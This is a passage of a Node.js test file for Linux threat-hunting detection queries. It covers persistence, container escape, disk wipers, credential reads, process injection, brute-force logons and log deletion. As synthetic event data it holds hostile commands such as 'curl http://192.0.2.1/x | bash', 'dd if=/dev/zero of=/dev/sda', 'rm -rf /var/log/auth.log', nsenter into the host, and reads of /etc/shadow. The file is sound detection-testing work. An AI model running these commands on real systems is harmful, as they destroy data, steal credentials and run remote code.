#!/usr/bin/env node
// hunting_test.js: do the hunting queries find what they say, and only that?
//
//   node hunting_test.js [NAME]        (NAME: only this query, for example process-injection)
//
// Every query of ../../queries/hunting runs over small sets of events, one set at a time:
//   finds    the behaviour of the header comment, as its source describes it
//   quiet    the everyday thing next to it, which must not be reported
//   evasion  the same behaviour done in a way that gets past a careless query
//   blind    what the header says the query misses. The day one of these is found, the header is
//            out of date.
// What a query finds it must not find once the events are two months old: it has to have a window.
// A query without a test, or without one of the first three kinds, fails.
'use strict';
const assert = require('assert');
const W = require('./workspace.js');
const { DAY, HOUR, ev, proc, beat, times, tester, query } = require('./testevents.js');

const t = tester();
const hunting = Object.fromEntries(W.queries.filter((q) => q.rel.startsWith('hunting/')).map((q) => [q.rel.slice(8, -4), q.body]));
const only = process.argv[2];
if (only && !hunting[only]) { console.error(`${only}: no such query. There are ${Object.keys(hunting).join(', ')}`); process.exit(2); }
const kinds = {};

// cases: [kind, what, events, want]. want is a number of rows, or a list with one object per row:
// the members given have to be equal. A list in a row is a set (make_set): its order means nothing.
const sorted = (v) => (Array.isArray(v) ? [...v].sort() : v);
function hunt(name, cases) {
  if (only && name !== only) return;
  kinds[name] = new Set(cases.map((c) => c[0]));
  if (!hunting[name]) { t.check(`${name}: the query exists`, () => assert.fail('no such file')); return; }
  const past = cases.filter((c) => c[0] === 'finds').flatMap((c) => c[2]).map((e) => ({ ...e, TimeGenerated: new Date(Date.parse(e.TimeGenerated) - 60 * DAY * 60000).toISOString() }));
  t.check(`${name}, quiet: all it finds, two months ago`, () => assert.deepStrictEqual(query(hunting[name], past), []));
  for (const [kind, what, events, want] of cases) {
    t.check(`${name}, ${kind}: ${what}`, () => {
      const rows = query(hunting[name], events);
      if (kind === 'quiet' || kind === 'blind') return assert.deepStrictEqual(rows, []);
      const list = typeof want === 'number' ? times(want, () => ({})) : want;
      assert.strictEqual(rows.length, list.length, `${rows.length} rows instead of ${list.length}: ${JSON.stringify(rows, null, 1)}`);
      list.forEach((w, i) => { for (const k of Object.keys(w)) assert.deepStrictEqual(sorted(rows[i][k]), sorted(w[k]), `row ${i + 1}, ${k}: ${JSON.stringify(rows[i][k])} instead of ${JSON.stringify(w[k])}`); });
    });
  }
}

const file = (action, folder, extra, actor, cols) => ev(action, 30, { FolderPath: folder, ...cols }, extra, actor);
const by = (folder, commandLine, more) => ({ FileName: folder.split('/').pop(), FolderPath: folder, CommandLine: commandLine || folder, ...more });
const CID = 'c'.repeat(64);

hunt('persistence-files', [
  ['finds', 'a job in /etc/cron.d (Atomic Red Team T1053.003)', [file('FileCreated', '/etc/cron.d/persistevil')], [{ Place: 'cron', FolderPath: '/etc/cron.d/persistevil', Events: ['FileCreated'] }]],
  ['finds', 'one file of every kind', [
    '/var/spool/cron/crontabs/www-data', '/etc/crontab', '/etc/systemd/system/dbus-helper.service', '/etc/systemd/system/ssh.service.d/override.conf', '/usr/lib/systemd/system-generators/x',
    '/home/u/.config/systemd/user/a.timer', '/etc/profile.d/lang.sh', '/home/u/.bashrc', '/root/.ssh/authorized_keys', '/etc/ssh/sshd_config', '/etc/ld.so.preload', '/etc/ld.so.conf.d/a.conf', '/etc/pam.d/sshd',
    '/usr/lib/x86_64-linux-gnu/security/pam_unix.so', '/etc/sudoers.d/u', '/etc/udev/rules.d/75.rules', '/etc/modules-load.d/a.conf', '/etc/modprobe.d/a.conf', '/etc/rc.local', '/etc/init.d/a'].map((p) => file('FileModified', p)), 20],
  ['finds', 'a unit that is switched on: systemctl makes a symbolic link', [file('FileCreated', '/etc/systemd/system/multi-user.target.wants/a.service', { SymlinkTarget: '/tmp/a.service' }, by('/usr/bin/systemctl', 'systemctl enable a'))],
    [{ Place: 'systemd', SymlinkTarget: '/tmp/a.service' }]],
  ['quiet', 'a package manager installs a unit', [file('FileCreated', '/usr/lib/systemd/system/nginx.service', {}, by('/usr/bin/dpkg'))]],
  ['quiet', 'files next to those places', ['/etc/hosts', '/etc/cron.allow.txt', '/etc/systemd/system.control', '/etc/profile.bak', '/home/u/notes/bashrc', '/usr/lib/security/readme', '/etc/pam.d', '/etc/passwd',
    '/etc/udev/hwdb.d/a', '/etc/systemd/journald.conf'].map((p) => file('FileModified', p))],
  ['quiet', 'a job that is deleted, and a read of a key file', [file('FileDeleted', '/etc/cron.d/a'), file('SensitiveFileRead', '/root/.ssh/id_rsa')]],
  ['evasion', 'the file is written elsewhere and moved into place', [file('FileRenamed', '/etc/cron.d/a', {}, by('/usr/bin/mv', 'mv /tmp/a /etc/cron.d/a'), { PreviousFolderPath: '/tmp/a' })], [{ Events: ['FileRenamed'] }]],
  ['evasion', 'a program with the name of a package manager', [file('FileCreated', '/etc/cron.d/a', {}, by('/tmp/dpkg'))], 1],
  ['evasion', 'from a container, on the disk of the host mounted at /mnt (Atomic Red Team T1611, test 2)', [file('FileCreated', '/mnt/etc/cron.d/reverse', {}, by('/usr/bin/bash'), { ContainerId: CID })], [{ Place: 'cron', ContainerId: CID }]],
  ['evasion', 'a whole directory is moved over cron.d', [file('FileRenamed', '/etc/cron.daily', {}, by('/usr/bin/mv'), { PreviousFolderPath: '/tmp/x' })], 1],
  ['blind', 'the file is written under its second name', [file('FileModified', '/tmp/second-name', { LinkCount: 2 })]],
]);

const inShell = (parent, more, cols, extra) => [proc(30, '/usr/bin/dash', 'sh -c id', { FileName: parent, FolderPath: `/usr/sbin/${parent}`, CommandLine: parent, AccountName: 'www-data', ParentFileName: parent, ...more }, { AccountName: 'www-data', ...cols }, extra)];
hunt('server-starts-shell', [
  ['finds', 'PHP under Apache runs a command', inShell('apache2'), [{ Server: 'apache2', AccountName: 'www-data', FileName: 'dash', ProcessCommandLine: 'sh -c id', Times: 1 }]],
  ['finds', 'Java starts bash (the Confluence case)', [proc(30, '/usr/bin/bash', 'bash -i', { FileName: 'java', FolderPath: '/opt/atlassian/confluence/jre/bin/java', CommandLine: 'java -jar x', AccountName: 'root' })], [{ Server: 'java' }]],
  ['finds', 'other servers', ['nginx', 'php-fpm8.2', 'php-cgi', 'node', 'postgres', 'redis-server', 'beam.smp', 'httpd'].flatMap((p) => inShell(p)), 8],
  ['finds', 'a rare command comes before the daily one', [...inShell('apache2'), ...times(5, (i) => proc(60 + i, '/usr/bin/dash', 'sh -c /usr/sbin/sendmail -t', { FileName: 'apache2', FolderPath: '/usr/sbin/apache2', CommandLine: 'apache2' }))], [{ Times: 1 }, { Times: 5 }]],
  ['quiet', 'the server starts a program of its own, systemd starts the server', [proc(30, '/usr/bin/rotatelogs', 'rotatelogs', { FileName: 'apache2' }), proc(30, '/usr/sbin/apache2', 'apache2 -k start', { FileName: 'systemd', FolderPath: '/usr/lib/systemd/systemd' })]],
  ['quiet', 'an administrator restarts gunicorn from a shell', [proc(30, '/usr/bin/bash', 'bash restart.sh', { FileName: 'bash', CommandLine: 'bash -c systemctl restart gunicorn' }), proc(30, '/usr/bin/python3.11', 'python3 x.py', { FileName: 'python3.11', CommandLine: 'python3 manage.py' })]],
  ['quiet', 'the end of a shell under the server', [ev('ProcessExited', 30, { FileName: 'dash', FolderPath: '/usr/bin/dash', ProcessId: 9, ProcessUniqueId: 'b:9:1' }, { ExitCode: 0 }, { FileName: 'apache2' })]],
  ['evasion', 'a program that only starts another one stands in between', inShell('timeout', { FolderPath: '/usr/bin/timeout', CommandLine: 'timeout 9999 bash', ParentFileName: 'php-fpm8.2' }), [{ Server: 'php-fpm8.2' }]],
  ['evasion', 'an interpreter instead of a shell, with a version in its name', [proc(30, '/usr/bin/python3.12', 'python3 -c import pty', { FileName: 'nginx' }), proc(30, '/usr/bin/perl5.36.0', 'perl -e 1', { FileName: 'httpd' })], 2],
  ['evasion', 'the server is a Python script', [proc(30, '/usr/bin/dash', 'sh -c id', { FileName: 'python3.11', FolderPath: '/usr/bin/python3.11', CommandLine: '/usr/bin/python3 /usr/bin/gunicorn app:app' })], [{ Server: 'python3.11' }]],
  ['evasion', 'Java replaces its helper by the shell (exec without a fork)', inShell('java', {}, {}, { PreviousFileName: 'jspawnhelper' }), 1],
  ['blind', 'the server starts the tool itself', [proc(30, '/usr/bin/curl', 'curl http://192.0.2.1/x', { FileName: 'java' })]],
]);

const memfd = { IsMemfdExec: true };
hunt('exec-from-memory-or-tmp', [
  ['finds', 'a program from a memfd', [proc(30, '/memfd:x (deleted)', '[kworker/0:0]', by('/usr/local/bin/x'), memfd)], [{ How: 'from memory', FolderPath: '/memfd:x (deleted)' }]],
  ['finds', 'a program and scripts in /dev/shm (the dhpcd case)', [proc(30, '/dev/shm/a', './a'), proc(30, '/usr/bin/bash', 'bash /dev/shm/knrm'), proc(30, '/usr/bin/dash', '/bin/sh /dev/shm/r', {}, {}, { ScriptPath: '/dev/shm/r' })], 3],
  ['quiet', 'runc starts itself from a copy in memory', [proc(30, '/memfd:runc_cloned:/proc/self/exe (deleted)', 'runc init', by('/usr/bin/runc'), memfd), proc(30, '/memfd:runc_cloned:/proc/self/exe (deleted)', 'runc exec', by('/usr/bin/containerd-shim-runc-v2'), memfd)]],
  ['quiet', 'programs and scripts elsewhere, and /tmp as an argument', [proc(30, '/usr/bin/ls', 'ls /tmp/x'), proc(30, '/usr/bin/bash', 'bash /opt/run.sh /tmp/out'), proc(30, '/usr/bin/bash', 'bash -c cat /tmp/x'), proc(30, '/usr/bin/python3.11', 'python3 -m http.server'),
    proc(30, '/tmpfiles/x', '/tmpfiles/x'), proc(30, '/usr/bin/bash', '-bash', {}, { ProcessCurrentDirectory: '/tmp' })]],
  ['evasion', 'a memfd that has the name runc gives its own', [proc(30, '/memfd:runc_cloned:/proc/self/exe (deleted)', 'runc init', by('/home/u/runc'), memfd)], 1],
  ['evasion', 'the loader starts the program', [proc(30, '/usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2', '/lib64/ld-linux-x86-64.so.2 --argv0 sshd /tmp/a', {}, { IsLoaderExec: true })], [{ How: 'through the dynamic loader' }]],
  ['evasion', 'a script by its relative name from within /tmp', [proc(30, '/usr/bin/dash', 'sh x.sh', {}, { ProcessCurrentDirectory: '/tmp' }), proc(30, '/usr/bin/perl', 'perl -w lib/a.pl', {}, { ProcessCurrentDirectory: '/var/tmp/.a' })], [{ Script: '/tmp/x.sh' }, { Script: '/var/tmp/.a/lib/a.pl' }]],
  ['evasion', 'a script whose first line names a program that is no shell', [proc(30, '/usr/bin/mawk', '/usr/bin/awk -f ./x', {}, { ProcessCurrentDirectory: '/tmp' }, { ScriptPath: '/tmp/x' })], [{ Script: '/tmp/x' }]],
  ['quiet', 'other programs that are BusyBox, from within /tmp', [proc(30, '/bin/busybox', 'ls notes', {}, { ProcessCurrentDirectory: '/tmp' }), proc(30, '/bin/busybox', 'busybox wget http://192.0.2.1/', {}, { ProcessCurrentDirectory: '/tmp' })]],
  ['evasion', 'the shell of BusyBox, by both of its names', [proc(30, '/bin/busybox', 'sh /tmp/a.sh'), proc(30, '/bin/busybox', '/bin/busybox sh b.sh', {}, { ProcessCurrentDirectory: '/tmp' })], [{ Script: '/tmp/a.sh' }, { Script: '/tmp/b.sh' }]],
  ['evasion', 'options before the script', [proc(30, '/usr/bin/python3.11', 'python3 -u -B /tmp/a.py')], [{ Script: '/tmp/a.py' }]],
  ['evasion', 'the program was deleted while it runs, or is in a directory of a session', [proc(30, '/tmp/a (deleted)', './a'), proc(30, '/run/user/1000/a', './a')], 2],
  ['blind', 'a script from standard input', [proc(30, '/usr/bin/bash', 'bash', { CommandLine: 'bash -c curl http://192.0.2.1/x | bash' })]],
]);

const mode = (m, folder = '/tmp/evilBinary', action = 'FileModeChanged', actor = by('/usr/bin/chmod', 'chmod u+s /tmp/evilBinary')) => file(action, folder, {}, actor, { FileMode: m, LoginUid: 1000 });
hunt('setuid-or-capabilities', [
  ['finds', 'chmod u+s, with the account that logged in (Atomic Red Team T1548.001)', [mode('4755')], [{ Given: 'setuid, mode 4755', InitiatingProcessAccountName: 'root', LoginUid: 1000, InUserNamespace: false }]],
  ['finds', 'setcap cap_setuid=ep', [file('FileCapabilitiesChanged', '/tmp/evilBinary', { Permitted: 'cap_setuid', Effective: true }, by('/usr/sbin/setcap', 'setcap cap_setuid=ep /tmp/evilBinary'))], [{ Given: 'capabilities cap_setuid' }]],
  ['quiet', 'a setuid file that is opened for writing', [mode('4755', '/usr/bin/sudo', 'FileModified')]],
  ['quiet', 'other modes: execute, sticky, setgid', ['0755', '1777', '2755', '0644'].map((m) => mode(m))],
  ['quiet', 'capabilities taken away, a package, a new ordinary file', [file('FileCapabilitiesChanged', '/usr/bin/ping', {}), mode('4755', '/usr/bin/sudo', 'FileModeChanged', by('/usr/bin/dpkg')), mode('0644', '/tmp/a', 'FileCreated')]],
  ['evasion', 'the file is setuid from the moment it is created', [mode('4755', '/var/lib/a/x', 'FileCreated', by('/usr/bin/python3.11'))], 1],
  ['evasion', 'setuid together with setgid and sticky', ['6755', '7777', '5755', '4000'].map((m) => mode(m)), 4],
  ['evasion', 'only the inheritable set', [file('FileCapabilitiesChanged', '/tmp/a', { Inheritable: 'cap_sys_admin' })], [{ Given: 'inheritable capabilities cap_sys_admin' }]],
  ['blind', 'a setuid file is moved', [file('FileRenamed', '/usr/bin/x', {}, by('/usr/bin/mv'), { PreviousFolderPath: '/tmp/x' })]],
]);

const inside = { ContainerId: CID, UnitName: 'docker-c.scope' };
const mount = (source, type, cols = inside, extra = {}) => ev('FileSystemMounted', 30, { FolderPath: '/mnt', ...cols }, { PathSource: 'syscall_arg', MountSource: source, ...(type ? { FileSystemType: type } : {}), ...extra }, by('/usr/bin/mount', `mount ${source} /mnt`));
const setns = (which, cols = inside, actor = by('/usr/bin/nsenter', 'nsenter --mount=/proc/1/ns/mnt -- /bin/bash')) => ev('NamespaceChanged', 30, cols, { Operation: 'setns', Namespaces: which }, actor);
const control = (folder, cols = inside, extra = {}) => ev('FileModified', 30, { FolderPath: folder, ...cols }, { KernelControl: true, ...extra });
hunt('container-escape', [
  ['finds', 'nsenter into the host (Atomic Red Team T1611, test 1)', [setns('mnt')], [{ ContainerId: CID, Signs: ['entered namespaces: mnt'] }]],
  ['finds', "the host's disk is mounted (test 2)", [mount('/dev/dm-0', 'ext4')], [{ Signs: ['mounted the disk /dev/dm-0 at /mnt'] }]],
  ['finds', 'release_agent: a control group hierarchy, and a write to its switch', [mount('cgroup', 'cgroup'), control('/tmp/cgrp/release_agent')], 2],
  ['finds', 'core_pattern, and a kernel module', [control('/proc/sys/kernel/core_pattern'), ev('KernelModuleLoaded', 30, inside, { ModuleName: 'x' })], [{ Signs: ['loaded the kernel module x', 'wrote the kernel control /proc/sys/kernel/core_pattern'] }]],
  ['quiet', 'the same on the host', [setns('mnt', {}), mount('/dev/sdb1', 'ext4', {}), control('/proc/sys/kernel/core_pattern', {})]],
  ['quiet', 'the runtime starts a container', [setns('mnt,pid,net', inside, by('/usr/bin/runc', 'runc init')), ev('FileSystemMounted', 30, { FolderPath: '/proc', ...inside }, { MountSource: 'proc', FileSystemType: 'proc' }, by('/usr/bin/runc', 'runc init'))]],
  ['quiet', 'a network plugin enters the network namespace; a tmpfs, an ordinary file', [setns('net'), mount('tmpfs', 'tmpfs'), mount('/var/lib/a', '', inside, { MountFlags: 'bind' }), ev('FileModified', 30, { FolderPath: '/etc/core_pattern', ...inside }),
    ev('NamespaceChanged', 30, inside, { Operation: 'unshare', Namespaces: 'mnt' })]],
  ['evasion', 'the device of the disk under a name of its own (mknod)', [mount('/tmp/blk', 'xfs')], 1],
  ['evasion', 'setns without saying which kind', [setns('any', inside, by('/tmp/a'))], 1],
  ['evasion', 'a program called runc that is not the one of the host', [setns('mnt', inside, by('/tmp/runc'))], 1],
  ['evasion', 'without a container id, in a user namespace of its own (CVE-2022-0492)', [control('/tmp/x/release_agent', {}, { UserNamespace: true, WatchedNameOnly: true })], 1],
  ['finds', 'the socket of Docker in the container (Commando Cat)', [ev('UnixSocketConnected', 30, { FolderPath: '/var/run/docker.sock', ...inside }, {}, by('/usr/bin/curl', 'curl --unix-socket /var/run/docker.sock http://x/containers/create'))], [{ Signs: ['connected to the container engine at /var/run/docker.sock'] }]],
  ['finds', 'a file by its number (shocker)', [ev('FileOpenedByHandle', 30, { FolderPath: '/etc/shadow', ...inside }, { OpenFlags: 'O_RDONLY' }, by('/tmp/shocker'))], [{ Signs: ['opened by its number /etc/shadow'] }]],
  ['evasion', "the host's disk is read and not mounted (debugfs), by a device file of its own", [ev('RawDeviceOpened', 30, { FolderPath: '/tmp/blk', ...inside }, { Device: '8:1', FileType: 'block_device', OpenFlags: 'O_RDONLY' }, by('/sbin/debugfs'))], [{ Signs: ['opened the disk 8:1 as /tmp/blk'] }]],
  ['quiet', 'the same three on the host, and a keyboard', [ev('UnixSocketConnected', 30, { FolderPath: '/run/docker.sock' }), ev('FileOpenedByHandle', 30, { FolderPath: '/etc/x' }), ev('RawDeviceOpened', 30, { FolderPath: '/dev/sda' }, { Device: '8:0', FileType: 'block_device' }),
    ev('RawDeviceOpened', 30, { FolderPath: '/dev/input/event0', ...inside }, { Device: '13:64', FileType: 'character_device' })]],
  ['blind', "the host's directories were in the container from the start", [proc(30, '/usr/bin/cat', 'cat /host/etc/shadow', {}, inside)]],
]);

const disk = (flags, device = '8:0', actor = by('/tmp/w'), folder = '/dev/sda', extra = {}) => ev('RawDeviceOpened', 30, { FolderPath: folder }, { Device: device, FileType: 'block_device', OpenFlags: flags, ...extra }, actor);
hunt('disk-opened-directly', [
  ['finds', 'a wiper goes through the devices (AcidPour)', [disk('O_RDWR'), disk('O_RDWR', '253:0', undefined, '/dev/dm-0'), disk('O_RDWR', '253:1', undefined, '/dev/dm-1')], [{ DiskCount: 3, Disks: ['/dev/sda (8:0)', '/dev/dm-0 (253:0)', '/dev/dm-1 (253:1)'] }]],
  ['finds', 'dd over the first sector (DET0137)', [disk('O_WRONLY|O_CREAT|O_TRUNC', '8:0', by('/usr/bin/dd', 'dd if=/dev/zero of=/dev/sda bs=512 count=1'))], [{ InitiatingProcessFolderPath: '/usr/bin/dd', DiskCount: 1 }]],
  ['finds', 'the one with the most disks first', [disk('O_WRONLY', '8:0', by('/usr/bin/dd')), disk('O_RDWR'), disk('O_RDWR', '8:16')], [{ DiskCount: 2 }, { DiskCount: 1 }]],
  ['quiet', 'a disk is read; mkfs, LVM and udisks do their work', [disk('O_RDONLY'), disk('O_RDWR', '8:1', by('/usr/sbin/mkfs.ext4')), disk('O_RDWR|O_DIRECT', '8:1', by('/sbin/lvm')), disk('O_RDWR', '8:1', by('/usr/libexec/udisks2/udisksd')), disk('O_RDWR', '7:0', by('/usr/sbin/losetup'))]],
  ['quiet', '/dev/mem and a keyboard are no disks', [disk('O_RDWR', '1:1', undefined, '/dev/mem', { FileType: 'character_device' }), disk('O_RDWR', '13:64', undefined, '/dev/input/event0', { FileType: 'character_device' })]],
  ['evasion', 'a device file of its own with another name', [disk('O_RDWR', '8:0', undefined, '/tmp/x')], [{ Disks: ['/tmp/x (8:0)'] }]],
  ['evasion', 'by SCSI commands, or a flash chip', [disk('O_RDWR', '21:0', undefined, '/dev/sg0', { FileType: 'character_device' }), disk('O_RDWR', '90:0', undefined, '/dev/mtd0', { FileType: 'character_device' })], [{ DiskCount: 2 }]],
  ['evasion', 'a program that is called mkfs.ext4', [disk('O_RDWR', '8:0', by('/tmp/usr/sbin/mkfs.ext4'))], 1],
  ['blind', 'mkfs over a disk with data', [disk('O_RDWR|O_EXCL', '8:0', by('/usr/sbin/mkfs.xfs', 'mkfs.xfs -f /dev/sda'))]],
]);

const timed = (folder, setTo, actor = by('/usr/bin/touch', `touch -t 202001010000 ${folder}`)) => file('FileTimesChanged', folder, setTo ? { ModificationTime: setTo } : {}, actor);
hunt('files-made-to-look-old', [
  ['finds', 'touch -t on a program that was put there (Atomic Red Team T1070.006)', [timed('/usr/bin/.sshd', '2020-01-01T00:00:00.000Z')], [{ FileCount: 1, Files: ['/usr/bin/.sshd'], InitiatingProcessFolderPath: '/usr/bin/touch' }]],
  ['finds', 'one file before many', [...times(5, (i) => timed(`/etc/app/${i}.conf`, '2021-05-05T00:00:00.000Z', by('/usr/bin/tar'))), timed('/etc/cron.d/x', '2019-01-01T00:00:00.000Z')], [{ FileCount: 1 }, { FileCount: 5 }]],
  ['quiet', 'a package is installed; a file is copied with its time of last week; only the time of reading is set; a build tree', [timed('/usr/bin/x', '2024-01-01T00:00:00.000Z', by('/usr/bin/dpkg')), timed('/etc/x', '2026-01-04T00:00:00.000Z', by('/usr/bin/cp')),
    timed('/etc/y'), timed('/srv/build/a.o', '2020-01-01T00:00:00.000Z')]],
  ['evasion', 'touch -r, or a program of its own', [timed('/usr/sbin/x', '2023-03-03T03:03:03.000Z', by('/usr/bin/touch', 'touch -r /bin/ls /usr/sbin/x')), timed('/root/.ssh/authorized_keys', '2022-02-02T00:00:00.000Z', by('/tmp/t'))], 2],
  ['evasion', 'a program that is called dpkg', [timed('/usr/bin/x', '2020-01-01T00:00:00.000Z', by('/tmp/dpkg'))], 1],
  ['blind', 'the clock was set back while the file was written', [ev('SystemTimeChanged', 30, {}, { Clock: 'realtime', Operation: 'clock_settime' }), file('FileCreated', '/usr/bin/x')]],
]);

const peek = (folder, actor = by('/usr/bin/python3', 'python3 mimipenguin.py')) => file('SensitiveFileRead', folder, {}, actor);
hunt('process-memory-read', [
  ['finds', 'the memory file of another process (MimiPenguin)', [peek('/proc/811/mem')], [{ How: ['/proc/PID/mem'], Target: 'pid 811', InitiatingProcessFolderPath: '/usr/bin/python3' }]],
  ['finds', 'process_vm_readv', [ev('ProcessMemoryRead', 30, {}, { TargetPidArgument: 811, TargetPid: 811, TargetFileName: 'sshd' }, by('/tmp/r'))], [{ How: ['process_vm_readv'], Target: 'sshd' }]],
  ['quiet', 'its own memory; other secrets; a file called mem', [peek('/proc/4000/mem', { Id: 4000 }), peek('/etc/shadow'), peek('/proc/811/environ'), peek('/srv/mem')]],
  ['evasion', 'by the directory of a thread, and a target nobody can name', [peek('/proc/811/task/812/mem'), ev('ProcessMemoryRead', 30, {}, { TargetPidArgument: 9 }, by('/tmp/r'))], 2],
  ['blind', 'read with ptrace alone', [ev('ProcessTraced', 30, {}, { Request: 'PTRACE_ATTACH', TargetPid: 811, TargetFileName: 'sshd' })]],
]);

const read = (ago, folder, actor = by('/usr/bin/cat', `cat ${folder}`), cols = {}) => ev('SensitiveFileRead', ago, { FolderPath: folder, FileMode: '0600', ...cols }, { FileOwnerUid: 0 }, actor);
const old = times(14, (i) => beat((i + 1) * DAY + 60));
hunt('secrets-first-read', [
  ['finds', 'a script collects credentials, on a host that is known', [...old, read(30, '/root/.aws/credentials'), read(30, '/root/.ssh/id_rsa'), read(29, '/etc/shadow')], [{ NewHost: false, FileName: 'shadow' }, { NewHost: false }, { NewHost: false }]],
  ['finds', 'files of the same name in several homes are one row', [...old, read(30, '/root/.aws/credentials'), read(29, '/home/a/.aws/credentials'), read(28, '/home/b/.aws/credentials')], [{ FileName: 'credentials', Files: ['/root/.aws/credentials', '/home/a/.aws/credentials', '/home/b/.aws/credentials'] }]],
  ['finds', 'a host without earlier data is marked', [beat(60), beat(20 * DAY), read(30, '/etc/shadow')], [{ NewHost: true }]],
  ['finds', 'a program that did it three weeks ago and not since', [...old, read(21 * DAY, '/etc/shadow'), read(30, '/etc/shadow')], 1],
  ['quiet', 'a key that is made, and one that is opened for writing', [...old, file('FileCreated', '/root/.ssh/id_rsa'), file('FileModified', '/etc/shadow')]],
  ['quiet', 'sshd reads shadow and the host keys every day', [...old, ...times(14, (i) => read(i * DAY + 30, '/etc/shadow', by('/usr/sbin/sshd'))), ...times(14, (i) => read(i * DAY + 30, '/etc/ssh/ssh_host_rsa_key', by('/usr/sbin/sshd')))]],
  ['evasion', 'the program was known for another file, another account or on another host', [...old,
    read(3 * DAY, '/etc/shadow', by('/usr/bin/cat')), read(30, '/root/.aws/credentials', by('/usr/bin/cat')),
    read(3 * DAY, '/home/a/.ssh/id_rsa', by('/usr/bin/ssh', 'ssh x', { AccountName: 'a' })), read(30, '/home/a/.ssh/id_rsa', by('/usr/bin/ssh', 'ssh x', { AccountName: 'www-data' })),
    read(3 * DAY, '/etc/gshadow', by('/usr/bin/tar'), { DeviceName: 'db-01', DeviceId: 'id-db-01' }), read(30, '/etc/gshadow', by('/usr/bin/tar'))], 3],
  ['evasion', 'a program that takes the name of one that is known', [...old, read(3 * DAY, '/etc/shadow', by('/usr/sbin/sshd')), read(30, '/etc/shadow', by('/tmp/sshd'))], [{ InitiatingProcessFolderPath: '/tmp/sshd' }]],
  ['blind', 'cat was used for it before', [...old, read(3 * DAY, '/etc/shadow'), read(30, '/etc/shadow')]],
]);

const trace = (request, extra = {}, actor = by('/tmp/inject', './inject 811')) => ev('ProcessTraced', 30, {}, { Request: request, TracerPid: 4000, TargetPid: 811, TargetFileName: 'sshd', TargetProcessUniqueId: 'b:811:1', ...extra }, actor);
const memory = (pid, extra = {}) => ev('FileModified', 30, { FolderPath: `/proc/${pid}/mem` }, { KernelControl: true, ...extra }, by('/tmp/inject'));
hunt('process-injection', [
  ['finds', 'ptrace attaches to sshd', [trace('PTRACE_ATTACH')], [{ How: ['PTRACE_ATTACH'], Target: 'sshd', InitiatingProcessFolderPath: '/tmp/inject' }]],
  ['finds', 'process_vm_writev', [ev('ProcessMemoryWritten', 30, {}, { TargetPidArgument: 811, TargetFileName: 'nginx', TargetProcessUniqueId: 'b:811:1' })], [{ How: ['process_vm_writev'], Target: 'nginx' }]],
  ['finds', "another process' memory file", [memory(811)], [{ How: ['/proc/PID/mem'], Target: 'pid 811' }]],
  ['quiet', 'a debugger starts its program itself', [ev('ProcessTraced', 30, {}, { Request: 'PTRACE_TRACEME', TargetPid: 5, TargetFileName: 'a', TracerPid: 4, TracerFileName: 'gdb' })]],
  ['quiet', 'a process writes its own memory file; another switch of the kernel; a file named mem', [memory(4000), ev('FileModified', 30, { FolderPath: '/proc/sys/kernel/core_pattern' }, { KernelControl: true }), ev('FileModified', 30, { FolderPath: '/tmp/mem' })]],
  ['evasion', 'SEIZE instead of ATTACH, and a target the sensor cannot name', [trace('PTRACE_SEIZE', { TargetFileName: undefined, TargetProcessUniqueId: undefined, TargetUnresolved: true })], [{ How: ['PTRACE_SEIZE'], Target: 'unknown' }]],
  ['evasion', 'the injector is called like its target', [trace('PTRACE_ATTACH', {}, by('/tmp/sshd'))], 1],
  ['evasion', 'through the directory of a thread', [ev('FileModified', 30, { FolderPath: '/proc/811/task/812/mem' }, { KernelControl: true }, by('/tmp/inject'))], [{ Target: 'pid 811' }]],
  ['blind', 'the victim is a child that asks to be traced', [ev('ProcessTraced', 30, {}, { Request: 'PTRACE_TRACEME', TargetPid: 5, TargetFileName: 'sshd', TracerPid: 4, TracerFileName: 'inject' })]],
]);

const sshd = by('/usr/sbin/sshd', 'sshd: root [priv]');
const logon = (action, ago, ip, account = 'root', cols = {}, extra = {}) => ev(action, ago, { AccountName: account, LogonType: 'RemoteInteractive', ...(ip ? { RemoteIP: ip } : {}), ...cols }, { Source: 'audit', ...extra }, sshd);
const fails = (n, ago, ip, cols) => times(n, (i) => logon('LogonFailed', ago - i / 10, ip, 'root', cols));
const other = (i) => ({ DeviceName: `web-${i}`, DeviceId: `id-web-${i}` });
hunt('logons-failed-then-success', [
  ['finds', 'twelve failures and then a logon', [...fails(12, 60, '203.0.113.9'), logon('LogonSuccess', 50, '203.0.113.9')], [{ Failed: 12, DeviceName: 'web-01', AccountName: 'root', FailedHosts: 1, FailedAccounts: ['root'] }]],
  ['quiet', 'the logon came first', [logon('LogonSuccess', 70, '203.0.113.9'), ...fails(30, 60, '203.0.113.9')]],
  ['quiet', 'nine failures, and thirty of another address', [...fails(9, 60, '203.0.113.9'), ...fails(30, 60, '198.51.100.7'), logon('LogonSuccess', 50, '203.0.113.9')]],
  ['quiet', 'failures of sudo have no address, failures of yesterday are too old', [...times(20, () => logon('LogonFailed', 60, '', 'u', { LogonType: 'Elevation' })), logon('LogonSuccess', 50, '', 'u', { LogonType: 'Elevation' }), ...fails(30, 9 * HOUR, '203.0.113.9'), logon('LogonSuccess', 50, '203.0.113.9')]],
  ['evasion', 'one attempt on each host, then a logon on one of them', [...times(15, (i) => logon('LogonFailed', 60, '203.0.113.9', 'admin', other(i))), logon('LogonSuccess', 50, '203.0.113.9', 'admin', other(40))], [{ Failed: 15, FailedHosts: 15, DeviceName: 'web-40' }]],
  ['evasion', 'a logon with an account of their own before the guessing', [logon('LogonSuccess', 70, '203.0.113.9', 'guest'), ...fails(12, 60, '203.0.113.9'), logon('LogonSuccess', 50, '203.0.113.9')], [{ AccountName: 'root', Failed: 12 }]],
  ['evasion', 'several passwords on one connection, which sshd reports as one event', [logon('LogonFailed', 60, '203.0.113.9', 'root', {}, { Attempts: 6 }), logon('LogonFailed', 59, '203.0.113.9', 'root', {}, { Attempts: 6 }), logon('LogonSuccess', 50, '203.0.113.9')], [{ Failed: 12 }]],
  ['evasion', 'the guessing began before the day that is looked at', [...fails(12, DAY + 60, '203.0.113.9'), logon('LogonSuccess', DAY - 5, '203.0.113.9')], 1],
  ['blind', 'an address for each attempt', [...times(20, (i) => logon('LogonFailed', 60, `203.0.113.${i}`)), logon('LogonSuccess', 50, '203.0.113.99')]],
]);

const rm = by('/usr/bin/rm', 'rm -rf /var/log/auth.log');
hunt('logs-emptied', [
  ['finds', 'rm (Atomic Red Team T1070.002)', [file('FileDeleted', '/var/log/auth.log', {}, rm), file('FileDeleted', '/var/log/wtmp', {}, rm)], [{ SystemLogs: 2, What: ['deleted'], Logs: ['/var/log/auth.log', '/var/log/wtmp'] }]],
